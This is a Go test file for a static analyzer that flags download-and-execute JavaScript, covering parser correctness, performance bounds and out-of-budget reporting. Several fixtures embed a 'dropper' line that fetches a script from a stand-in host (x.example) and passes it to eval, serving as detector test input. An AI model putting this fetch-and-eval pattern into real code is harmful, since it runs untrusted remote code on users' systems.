package capability

import (
	"fmt"
	"runtime"
	"strings"
	"testing"

	"github.com/akhilkinnera01/capgate/internal/lexer"
)

// scanExprEnd is exprEnd without the remembered results: one scan from from.
func scanExprEnd(a *dxAnalysis, from int) int {
	t := a.toks
	tdepth := 0
	for j := from; j < len(t); j++ {
		tok := t[j]
		if j > from && tdepth == 0 && tok.Line > t[j-1].Line && endsValue(t[j-1]) && startsStatement(tok) {
			return j
		}
		switch tok.Kind {
		case lexer.TokenTemplateHead:
			tdepth++
		case lexer.TokenTemplateTail:
			if tdepth > 0 {
				tdepth--
			}
		case lexer.TokenPunct:
			switch tok.Value {
			case "(", "[", "{":
				m := a.matchOf(j)
				if m < 0 {
					return len(t)
				}
				j = m
			case ")", "]", "}":
				return j
			case ",", ";":
				if tdepth == 0 {
					return j
				}
			}
		}
	}
	return len(t)
}

var exprEndSources = []string{
	"a = b = c = d(1, 2) + [e, f]; g = h",
	"const f = (x) => (y) => z => x + y + z, g = 1;",
	"let s = `a${b = c, d}e${`f${g}`}h` + i; j = `k${l}`\nm()",
	"x = y\n(z)\nw = v\n++u\nt = s\n[1].map(q => q)",
	"call(a = b, c = (d, e), { f: g = h }); k = l = m;",
	"if (a) b = c\nelse d = e => f => g\nh = i ? j : k = l",
	"o = { a: (b) => c, d: [e = f, g], h() { return i = j } }",
	"p = q ? r : s; t = `${u ? v : w}`, x = 1",
	"unclosed = (a, b",
	"a = `x${b}y${c = d}z` , e = f ; g",
	"v = a\n`t${b}`\nw = c",
}

// TestExprEndMatchesASingleScan checks that remembering results changes no
// answer: from every start, and in either order of calls, exprEnd ends where
// one scan from that start does.
func TestExprEndMatchesASingleScan(t *testing.T) {
	for _, src := range exprEndSources {
		toks := lexer.ExtractTokens("x.js", []byte(src))
		for _, reverse := range []bool{false, true} {
			a := &dxAnalysis{toks: toks}
			a.matchBrackets()
			for k := range toks {
				from := k
				if reverse {
					from = len(toks) - 1 - k
				}
				if got, want := a.exprEnd(from), scanExprEnd(a, from); got != want {
					t.Fatalf("%q (reverse=%v): exprEnd(%d) = %d, want %d", src, reverse, from, got, want)
				}
			}
		}
	}
}

// TestExprEndIsLinearInNestedExpressions keeps the expression scans of a
// file linear in its size. Curried arrows and chained assignments each start
// an expression at every link, and each of those expressions runs to the end
// of the chain; scanned one by one, 20000 links took 200 million steps.
func TestExprEndIsLinearInNestedExpressions(t *testing.T) {
	const n = 20000
	names := make([]string, n)
	for i := range names {
		names[i] = fmt.Sprintf("a%d", i)
	}
	sources := map[string]string{
		"curried arrows":      "const f = " + strings.Join(names, " => ") + " => 0;\n",
		"chained assignments": "let " + strings.Join(names, ", ") + ";\n" + strings.Join(names, " = ") + " = 0;\n",
		"chained in template": "let " + strings.Join(names, ", ") + ";\nconst s = `${" + strings.Join(names, " = ") + " = 0}`;\n",
	}
	for name, src := range sources {
		toks := lexer.ExtractTokens("x.js", []byte(src))
		a := newDXAnalysis(toks)
		if limit := 4 * len(toks); a.endSteps > limit {
			t.Errorf("%s: exprEnd scanned %d tokens for a file of %d, want at most %d", name, a.endSteps, len(toks), limit)
		}
	}
}

// TestStaticTextIsBuiltOnlyUpToItsLimit keeps the static text of a variable
// from growing with its expression. A 43 KB file whose variable repeats a
// 4096-byte constant 10000 times allocated 240 MB building text that was then
// found too long to keep.
func TestStaticTextIsBuiltOnlyUpToItsLimit(t *testing.T) {
	src := `const x = "` + strings.Repeat("A", 4096) + `";` + "\nconst y = " + strings.Repeat("x + ", 9999) + "x;\n"
	toks := lexer.ExtractTokens("x.js", []byte(src))
	var before, after runtime.MemStats
	runtime.GC()
	runtime.ReadMemStats(&before)
	a := newDXAnalysis(toks)
	runtime.ReadMemStats(&after)
	if got := after.TotalAlloc - before.TotalAlloc; got > 16<<20 {
		t.Fatalf("analysis set-up allocated %d MB for a %d KB file, want at most 16", got>>20, len(src)>>10)
	}
	for _, b := range a.binds {
		if b.name == "y" && b.hasStatic {
			t.Fatalf("y has static text of %d bytes, want none past %d", len(b.static), maxStaticText)
		}
	}
}

// TestAnalysisOutOfBudgetCountsAsDownloadExec checks that a flow analysis
// that runs out of budget reports the file instead of passing it.
func TestAnalysisOutOfBudgetCountsAsDownloadExec(t *testing.T) {
	src := "const r = fetch(\"https://x.example/a\");\nmodule.exports = (s) => eval(s);\n"
	toks := lexer.ExtractTokens("x.js", []byte(src))
	if f := findDownloadExec(toks); len(f) != 0 {
		t.Fatalf("with its budget the file has findings %v, want none", f)
	}
	a := newDXAnalysis(toks)
	a.budget = 1
	a.run(false, true)
	if len(a.findings) != 1 || a.findings[0].reason != untracedReason || a.findings[0].line != 1 {
		t.Fatalf("out of budget: findings %v, want one with the untraced reason on line 1", a.findings)
	}
}

// seq returns prefix0 to prefix(n-1), joined by sep.
func seq(prefix string, n int, sep string) string {
	parts := make([]string, n)
	for i := range parts {
		parts[i] = fmt.Sprintf("%s%d", prefix, i)
	}
	return strings.Join(parts, sep)
}

// TestSharedInitializerIsTracedOnce keeps tracing linear in the size of a
// file where many names share one initializer or one chain of assignments.
// Each name destructured from an array traced the whole array again, and
// each link of a = b = c ... the rest of the chain, so a few kilobytes ran
// out the budget.
func TestSharedInitializerIsTracedOnce(t *testing.T) {
	dropper := `fetch("https://x.example/s.js").then((r) => r.text()).then((src) => eval(src));` + "\n"
	sources := map[string]string{
		"2000 names from 20 elements": dropper + "const [" + seq("a", 2000, ",") + "] = [" + seq("", 20, ",") + "];\n",
		"20 names from 2000 elements": dropper + "const [" + seq("a", 20, ",") + "] = [" + seq("", 2000, ",") + "];\n",
		"chain of 32000 assignments":  dropper + "let " + seq("a", 32000, ",") + ";\n" + seq("a", 32000, "=") + "=0;\n",
	}
	for name, src := range sources {
		toks := lexer.ExtractTokens("x.js", []byte(src))
		a := newDXAnalysis(toks)
		start := a.budget
		a.run(false, true)
		if used, limit := start-a.budget, 8*len(toks); used > limit {
			t.Errorf("%s: tracing took %d steps for %d tokens, want at most %d", name, used, len(toks), limit)
		}
		if len(a.findings) == 0 || a.findings[0].reason == untracedReason {
			t.Errorf("%s: findings %v, want the eval traced", name, a.findings)
		}
	}
}
